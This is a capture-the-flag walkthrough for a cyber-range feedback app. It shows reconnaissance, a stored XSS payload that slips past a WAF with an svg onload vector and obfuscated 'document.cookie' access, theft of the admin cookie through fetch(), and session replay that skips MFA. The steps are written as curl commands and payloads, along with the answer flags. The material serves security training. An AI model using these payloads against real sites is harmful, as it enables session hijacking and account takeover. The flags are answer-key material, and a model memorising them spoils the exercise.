# Red Team Attack Path Walkthrough: "Cookies Reuse & MFA Bypass"
**Target Host**: `http://feedback.admin.local:3075` (or `http://localhost:3075`)  
**Scenario**: Admin Feedback System - Session Replay & MFA Bypass  
**Flag Format**: `SCENARIO75{answer}`

---

## 🎯 Attack Chain Overview

```
[Phase 1: Reconnaissance]
  ├── Inspect HTTP Response Headers (X-Powered-By: Node.js)
  ├── Inspect HTML Source Code Comments (Hint: robots.txt)
  ├── Inspect /robots.txt (Disallow: /api/verify-mfa, /dashboard)
  └── Inspect Pre-Authentication Cookies (pre_mfa_session, HttpOnly: False)
          │
          ▼
[Phase 2: Defense Evasion (WAF & XSS)]
  ├── Identify Feedback Submission Method (POST only)
  ├── Test Standard XSS (<script> -> Blocked by WAF: 403 Forbidden)
  ├── Discover WAF Filter Bypass (<svg onload=...>)
  ├── Bypass Keyword Filter via JS Bracket Notation (window['docu'+'ment']['coo'+'kie'])
  └── Execute Cookie Exfiltration via fetch() API
          │
          ▼
[Phase 3: Initial Access (MFA Bypass & Session Replay)]
  ├── Intercept Stolen Admin Session Cookie (adm_sess_...)
  ├── Replay Stolen Session directly to /dashboard (Bypassing /api/verify-mfa)
  ├── Confirm XSS Reflection inside Container (.xss-payload)
  └── Capture Final Victory Flag: SCENARIO75{RED_C00k13_MFA_Byp4ss_0wn3d}
```

---

## 🔍 Phase 1: Reconnaissance

### Step 1.1: Identify Server Technology via Response Headers
Run a basic `curl` request to fetch headers from the root URL:
```bash
curl -I http://feedback.admin.local:3075/
```
**Observation**:
```http
HTTP/1.1 200 OK
X-Powered-By: Node.js
Set-Cookie: pre_mfa_session=pending_mfa_verification; Path=/
```
- **Flag Captured**: `SCENARIO75{Node.js}`

---

### Step 1.2: Source Code Inspection & ASCII Art Comment
Inspect the HTML source code of the homepage:
```bash
curl -s http://feedback.admin.local:3075/ | grep -A 6 "PT Nauli Mula Data"
```
**Observation**:
```html
<!--
  ========================================================================
   [!] PT Nauli Mula Data - Cyber Range Training Environment
   [!] Reconnaissance Hint:
       Notice restricted administrative routes listed in /robots.txt
       FLAG: SCENARIO75{robots.txt}
  ========================================================================
-->
```
- **Flag Captured**: `SCENARIO75{robots.txt}`

---

### Step 1.3: Hidden Paths in `robots.txt`
Fetch the `robots.txt` file:
```bash
curl -s http://feedback.admin.local:3075/robots.txt
```
**Observation**:
```text
User-agent: *
Disallow: /api/verify-mfa
Disallow: /dashboard
```
- **Flags Captured**:
  - `SCENARIO75{/api/verify-mfa}`
  - `SCENARIO75{/dashboard}`

---

### Step 1.4: Pre-Authentication Session Cookie Analysis
Analyze the session cookie issued on the first visit:
```bash
curl -c cookies.txt -s http://feedback.admin.local:3075/ > /dev/null
cat cookies.txt
```
**Observation**:
- Cookie Name: `pre_mfa_session`
- Cookie Value: `pending_mfa_verification`
- `HttpOnly`: `False` (accessible via JavaScript in DOM)
- **Flags Captured**:
  - `SCENARIO75{pre_mfa_session}`
  - `SCENARIO75{pending_mfa_verification}`
  - `SCENARIO75{False}`

---

## 🛡️ Phase 2: Defense Evasion (WAF & XSS)

### Step 2.1: Discover Feedback Submission Endpoint Method
Test sending a `GET` request to `/api/feedback`:
```bash
curl -i -X GET http://feedback.admin.local:3075/api/feedback
```
**Response**:
`HTTP/1.1 405 Method Not Allowed` -> The endpoint strictly enforces `POST`.
- **Flag Captured**: `SCENARIO75{POST}`

---

### Step 2.2: Test WAF Filter Behavior
Submit a standard XSS payload:
```bash
curl -i -X POST http://feedback.admin.local:3075/api/feedback \
  -H "Content-Type: application/json" \
  -d '{"author": "attacker", "category": "security", "comments": "<script>alert(1)</script>"}'
```
**Response**:
```http
HTTP/1.1 403 Forbidden
{"error":"WAF Protection: Malicious script pattern detected (<script>)","statusCode":403}
```
- The WAF intercepts `<script>` tags and returns HTTP 403 Forbidden.
- **Flags Captured**:
  - `SCENARIO75{403}`
  - `SCENARIO75{<script>}`

---

### Step 2.3: Bypass WAF using HTML5 `<svg>` Elements
Test alternative HTML5 vectors such as `<svg>` with `onload`:
```bash
curl -i -X POST http://feedback.admin.local:3075/api/feedback \
  -H "Content-Type: application/json" \
  -d '{"author": "attacker", "category": "security", "comments": "<svg onload=alert(1)>"}'
```
**Response**: `HTTP/1.1 200 OK` (Accepted by WAF!)
- **Flag Captured**: `SCENARIO75{<svg>}`

---

### Step 2.4: Cookie Keyword Obfuscation & Fetch Exfiltration
The WAF blocks direct mentions of `document.cookie`. We use JavaScript bracket notation string concatenation to bypass it:
```javascript
window['docu'+'ment']['coo'+'kie']
```
Combine this with the `fetch()` API to exfiltrate the victim admin's cookie:
```html
<svg onload="fetch('/api/exfiltrate?cookie='+encodeURIComponent(window['docu'+'ment']['coo'+'kie']))">
```

Submit the final weaponized payload:
```bash
curl -i -X POST http://feedback.admin.local:3075/api/feedback \
  -H "Content-Type: application/json" \
  -d '{"author": "attacker", "category": "security", "comments": "<svg onload=\"fetch(\x27/api/exfiltrate?cookie=\x27+encodeURIComponent(window[\x27docu\x27+\x27ment\x27][\x27coo\x27+\x27kie\x27]))\">"}'
```
**Response**: `HTTP/1.1 200 OK`
- **Flags Captured**:
  - `SCENARIO75{window['docu'+'ment']['coo'+'kie']}`
  - `SCENARIO75{fetch}`

---

## 🔓 Phase 3: Initial Access (MFA Bypass & Session Replay)

### Step 3.1: Stolen Admin Cookie Acquisition
When the administrator views the queued feedback, the payload executes and delivers the administrator's privileged session token:
`adm_sess_9a8b7c6d5e4f3a2b1c`
- **Flag Captured**: `SCENARIO75{adm_sess}`

---

### Step 3.2: MFA Endpoint Bypass via Session Replay
The application flaw allows authenticated sessions to bypass the `/api/verify-mfa` gateway entirely if a valid `adm_sess` cookie is supplied.

Directly access `/dashboard` with the stolen cookie:
```bash
curl -s http://feedback.admin.local:3075/dashboard \
  --cookie "session_id=adm_sess_9a8b7c6d5e4f3a2b1c"
```
**Observation**:
- HTTP 200 OK returned immediately without MFA challenge.
- **Flag Captured**: `SCENARIO75{/api/verify-mfa}`

---

### Step 3.3: Confirm Payload Reflection & Retrieve Final Victory Flag
In the rendered dashboard DOM:
1. The feedback payload container has class `xss-payload`:
   ```html
   <div class="xss-payload" id="xssPayloadContainer">
   ```
   - **Flag Captured**: `SCENARIO75{xss-payload}`

2. Inside the victory badge:
   ```html
   <div class="flag-value">SCENARIO75{RED_C00k13_MFA_Byp4ss_0wn3d}</div>
   ```
   - **🏆 FINAL VICTORY FLAG**: `SCENARIO75{RED_C00k13_MFA_Byp4ss_0wn3d}`
